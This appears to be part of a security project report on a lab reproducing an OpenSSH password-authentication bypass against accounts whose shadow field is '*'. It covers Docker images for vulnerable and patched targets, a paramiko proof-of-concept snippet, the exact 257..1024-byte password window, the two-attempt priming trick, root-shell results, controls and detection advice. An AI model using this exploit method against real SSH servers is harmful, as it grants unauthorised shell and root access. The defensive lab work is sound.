# Report notes — Environment & PoC (Mikhail's sections)

Blocks below map to the project plan sections **2 (Vulnerable Environment
Preparation)**, **3 (Exploit Development and PoC)** and the environment
half of **4 (Testing and Verification)**. Written to be pasted/adapted
into the final report. Numbers in the test matrix are from a real run —
raw log: `evidence/test-run-*.log`.

---

## 1. Laboratory architecture (plan section 2)

Two Docker containers, identical provisioning, **one variable differs —
the openssh package version**:

| | vulnerable | patched |
|---|---|---|
| base image | `alpine:3.15` (3.15.11) | `alpine:3.22` (3.22.8) |
| openssh (apk) | `openssh-8.8_p1-r1` (EOL branch, never patched) | `openssh-10.0_p1-r12` (distro security update; fix backported from upstream 10.6p2) |
| sshd banner | `SSH-2.0-OpenSSH_8.8` | `SSH-2.0-OpenSSH_10.0` |
| libc | musl, sshd linked **without PAM** | same |
| host port | `127.0.0.1:2222` | `127.0.0.1:2223` |

**Why Alpine 3.15 for the vulnerable side.** The obvious choice —
`alpine:3.21` + `apk add openssh` — no longer works: Alpine publishes
only the latest package build per branch, and every branch from 3.16 up
already carries the security update (e.g. 3.21 → `9.9_p2-r1`). Alpine
3.15 is EOL and **never received a patch** (advisory table: "< 3.16 — no
patch available"), so a plain `apk add openssh-server` there reproducibly
installs a pre-10.6p2 sshd on any machine, today or in a year. No source
builds, no pinned .apk files, no rotting mirrors.

**Why Alpine 3.22 for the patched side.** It demonstrates the
"distribution-specific security update" path from the mitigation plan
(`apk upgrade openssh` → 10.0_p1-r11, the backported fix) rather than a
whole-distro jump. The upstream fix itself is OpenSSH 10.6p2, commit
`4353fdc43ef6`: `auth-passwd.c` now rejects a `crypt()` match when the
shadow field is shorter than 4 characters — `*` can never match again.

Accounts (both images):

- `victim` — `/etc/shadow` field forced to `*` (the "no password set /
  key-only account" state; Alpine's own `root` has looked like this since
  3.16). The bypass target.
- `root` — also `*`, for the root-login variant (`PermitRootLogin yes`
  is set in the lab config; note OpenSSH blocks root *password* auth by
  default via `prohibit-password` regardless of this bug).
- `donor` — real password (`Sup3rSecret!23`), stored as a `$6$` hash.
  **Required by the exploit mechanism**, not decoration: sshd's
  `pick_salt()` borrows a salt from an account with a valid `$5$`/`$6$`
  hash when the target's shadow field offers no salt. A machine where
  every account is `*`/`!` is not exploitable through this path.

sshd configuration additions (explicit, although they match Alpine
defaults): `PasswordAuthentication yes`, `PermitEmptyPasswords no`,
`MaxAuthTries 6`, `LogLevel VERBOSE`. The daemon runs `sshd -D -e`, so
all auth events land in `docker logs` — that is where the
`Accepted password for victim` evidence comes from.

Isolation: dedicated bridge network `sshole_labnet`; ports published on
`127.0.0.1` only; containers unprivileged, no volume mounts, no real
credentials. Exploitation traffic cannot leave the host.

## 2. PoC design (plan section 3)

`poc/exploit.py`, Python 3 + paramiko, four modes (`exploit`, `scan`,
`controls`, `check`).

The central implementation detail: **both password attempts must happen
inside one SSH connection.** A naive script that reconnects per attempt
never succeeds — attempt #1 exists only to prime sshd's static salt
cache (`pick_salt()`), and the cache lives in the per-connection
`sshd-session` process. With paramiko this means driving
`Transport.auth_password()` twice on the same transport, catching the
`AuthenticationException` from the first call:

```python
t = paramiko.Transport((host, port))
t.start_client()
try:
    t.auth_password(user, long_pw)        # attempt 1: primes cache, fails
except paramiko.AuthenticationException:
    pass
t.auth_password(user, long_pw)            # attempt 2: strcmp("*","*") → in
chan = t.open_session(); chan.exec_command(cmd)
```

Payload: `"A" * size`, default size 300 (middle of the 257..1024
window). Post-login the PoC opens a session channel and runs `--cmd`
(default `id`) to prove the access level.

Modes:

- `exploit` — the two-attempt bypass; `--prime-short` variant proves
  attempt #1 does not need to be oversized itself (its only job is to
  warm the cache and fail).
- `scan` — password-size boundary mapping: each size gets a fresh
  connection, tested both as 2-attempt (prime+payload) and 1-attempt
  (payload only). Documents the exact edges: ≤256 rejected (musl hashes
  normally), 257..1024 accepted, ≥1025 rejected (OpenSSH
  `MAX_PASSWORD_LEN`), and shows a single attempt never works.
- `controls` — proves the lab is not an open door: short wrong password
  rejected (1 and 2 attempts), empty password rejected
  (`PermitEmptyPasswords no`), donor's correct password accepted in one
  attempt, donor + oversized password rejected (his real `$6$` hash
  never equals `*` — the bug needs a literal `*` shadow field).
- `check` — non-destructive recon: banner grab + precondition checklist.

`poc/repro_ssh.sh` reproduces the same bypass with a **stock OpenSSH
client** (no Python): `NumberOfPasswordPrompts=2` keeps one connection
open for both prompts, `SSH_ASKPASS_REQUIRE=force` + a helper script
feeds the 300-byte password to each prompt. Good for the demo video —
the terminal visibly shows `Permission denied, please try again.` and
then lands `uid=1001(victim)`.

## 3. Test matrix results (plan section 4, environment half)

Full raw log: `evidence/test-run-20261215-093655.log` (every probe below
is quoted from it).

### 3.1 Exploit variants — vulnerable target (OpenSSH_8.8, 127.0.0.1:2222)

| Probe | Attempts (one connection) | Result |
|---|---|---|
| `victim`, 300 B payload | 300 B → rejected, 300 B → **ACCEPTED** | shell as `uid=1001(victim)` |
| `victim`, `--prime-short` (attempt #1 = short `"prime"`) | short → rejected, 300 B → **ACCEPTED** | proves attempt #1 only primes the salt cache; it need not be oversized |
| `victim`, 257 B (lower edge) | 2 attempts | **ACCEPTED** |
| `victim`, 1024 B (upper edge) | 2 attempts | **ACCEPTED** |
| `victim`, 256 B (just below window) | 2 attempts | rejected — musl still hashes it normally |
| `victim`, 1025 B (just above window) | 2 attempts | rejected — OpenSSH `MAX_PASSWORD_LEN` cut |
| `root`, 300 B | 2 attempts | **ACCEPTED**, `uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),...` |

### 3.2 Password-size boundary scan — vulnerable target

Each size = fresh connection; column 2 = priming attempt + payload,
column 3 = payload as the ONLY attempt:

```
  size | 2 attempts (prime+payload)   | 1 attempt only
------------------------------------------------------------
    10 | rejected                     | rejected
   255 | rejected                     | rejected
   256 | rejected                     | rejected
   257 | ACCEPTED                     | rejected        <-- bypass window
   258 | ACCEPTED                     | rejected        <-- bypass window
   300 | ACCEPTED                     | rejected        <-- bypass window
   512 | ACCEPTED                     | rejected        <-- bypass window
  1023 | ACCEPTED                     | rejected        <-- bypass window
  1024 | ACCEPTED                     | rejected        <-- bypass window
  1025 | rejected                     | rejected
  2000 | rejected                     | rejected
------------------------------------------------------------
accepted range: 257..1024 bytes
```

Two facts this table nails down: the window is exactly **257..1024
bytes** (musl `KEY_MAX`=256 below, OpenSSH `MAX_PASSWORD_LEN`=1024
above), and a **single attempt never succeeds** — the two-attempt
same-connection pattern is mandatory, not folklore.

### 3.3 Controls — vulnerable target (the lab is not an open door)

```
victim + short wrong password (1 attempt)       -> rejected
victim + short wrong password (2 attempts)      -> rejected
victim + EMPTY password (PermitEmptyPasswords no) -> rejected
donor  + correct real password (1 attempt)      -> ACCEPTED  uid=1000(donor)
donor  + 300 B oversized password (2 attempts)  -> rejected  (crypt → "*" ≠ his $6$ hash)
```

The donor control is the important one: an account with a **real hash**
survives the oversized-password attack even on the vulnerable build —
the bypass needs the literal `*` shadow field.

### 3.4 Patched target (OpenSSH_10.0 / 10.0_p1-r12, 127.0.0.1:2223)

Same PoC, same accounts, same config (plus `PerSourcePenalties no`, see
§4.4): `victim` and `root` exploits **rejected**; boundary scan — **no
size accepted** (all 11 sizes, both columns); controls all green —
donor's correct password still accepted, so rejections are the auth fix
working, not a lockout. Server logs show clean
`Failed password for victim ... ssh2` pairs instead of `Accepted`.

### 3.5 Server-side log evidence (vulnerable target)

```
Accepted password for victim from 172.18.0.1 port 55012 ssh2
Accepted password for root   from 172.18.0.1 port 47304 ssh2
```

Note how ordinary it looks: to a log reader this is a **successful
password login** — no anomaly signature, which is why detection guidance
focuses on oversized-password artifacts and `*`-account inventory
(`awk -F: '$2 == "*" {print $1}' /etc/shadow`).

### 3.6 Stock ssh client reproduction (no Python)

`poc/repro_ssh.sh 2222 victim` — one connection, two prompts via
`NumberOfPasswordPrompts=2` + `SSH_ASKPASS`:

```
Permission denied, please try again.
uid=1001(victim) gid=1001(victim) groups=1001(victim)
```

## 4. Difficulties faced (for report section IV)

Real ones, from this build:

1. **"Fresh Alpine is already patched."** First attempt was
   `alpine:3.21` + `apk add openssh` — silently installs the fixed
   `9.9_p2-r1`, and the exploit "mysteriously" fails. Alpine repos keep
   only the newest build per branch, so version pinning by
   `openssh=9.9_p2-r0` does not resolve either. Solution: an EOL branch
   (3.15) that never got a patch — reproducible forever.
2. **The one-attempt PoC that doesn't.** The public CVE text reads like
   "send a long password, get in". Sending one long password per
   connection fails every time; the bypass needs two attempts inside the
   same connection because of the `pick_salt()` static-cache/musl
   static-buffer interaction. Found by reading the pre-patch
   `auth-passwd.c`/`xcrypt.c` paths and confirmed by the `scan` mode
   (1-attempt column: rejected at every size).
3. **The donor account nobody mentions.** Without at least one
   `$5$`/`$6$` hash on the box, `pick_salt()` has nothing to borrow and
   the `*`-account bypass does not fire. Our first image had only `*`
   accounts and "should have been" vulnerable but wasn't.
4. **The patched target started refusing EVERYONE mid-test.** After the
   boundary scan, even the donor's correct password was rejected on the
   patched container. Not an auth bug: OpenSSH 10.x enables
   `PerSourcePenalties` by default — a source IP that produces a burst of
   failed authentications gets its connections dropped outright (we
   watched the penalty escalate 5 s → 19 s in `docker logs`:
   `srclimit_penalise: ... penalty: failed authentication`). Our own scan
   had put the test host into the penalty box. Fix: restart the patched
   container between test blocks and run the penalty-triggering scan
   last. Bonus finding for the defense section: on patched builds,
   brute-force attempts get rate-limited on top of being rejected.
